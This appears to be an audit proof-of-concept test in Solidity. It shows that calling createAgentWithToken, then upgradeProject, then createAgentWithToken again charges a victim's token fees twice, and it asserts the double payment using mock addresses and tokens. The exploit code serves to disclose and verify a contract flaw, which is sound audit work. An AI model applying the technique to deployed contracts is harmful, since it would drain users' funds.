// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        uint256 cost = 100;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, cost * 10);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory prop = "prop";
        string memory url1 = "url1";
        string memory url2 = "url2";
        uint256 balBefore = mockToken.balanceOf(victim);

        vm.startPrank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, prop, address(0), url1, address(mockToken)
        );
        blueprint.upgradeProject(projectId);

        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                projectId,
                prop,
                address(0),
                url2,
                address(mockToken)
            )
        );
        vm.stopPrank();

        assertTrue(ok, "second create reverted");
        assertEq(mockToken.balanceOf(victim), balBefore - 2 * cost, "fees not paid twice");
        assertTrue(req1 != bytes32(0), "first request missing");
    }
}
